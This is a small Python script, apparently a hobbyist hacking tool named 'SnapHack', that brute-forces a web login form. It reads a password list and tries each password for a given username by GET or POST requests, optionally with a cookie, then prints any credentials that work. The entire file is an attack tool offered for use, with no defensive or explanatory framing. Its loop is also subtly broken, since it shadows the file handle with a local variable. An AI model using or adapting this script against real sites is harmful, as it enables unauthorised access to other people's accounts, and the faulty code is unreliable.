import subprocess
import pyfiglet
import requests

text =pyfiglet.figlet_format("SnapHack")
print (text)
url = input('[+] Enter Page URL: ')
username = input('[+] Enter Username: ')
password_file = input('[+] Enter Password File: ')
login_failed_string = input('[+] Enter String That Occurs When Login Fails: ')
cookie_value = input('Enter Cookie Value(Optional): ')

def cracking(username,url):
     for password in password:
          password = password.strip()
          print('Trying: ' + password)
          data = {'username':username, 'password':password, 'Login':'Next'}
          if cookie_value != '':
               response = requests.get(url, params={'username':username, 'password':password, 'Login':'Login'}, cookies = {'Cookie': cookie_value})
          else:
               response = requests.post(url, data=data)
          if login_failed_string in response.content.decode():
               pass
          else:
               print('[+] Found Username: ==> ' + username)
               print('[+] Found Password: ==> ' + password)
               exit()
               



with open(password_file, 'r') as password:
     cracking(username,url)
print('[!!] Password Not In List')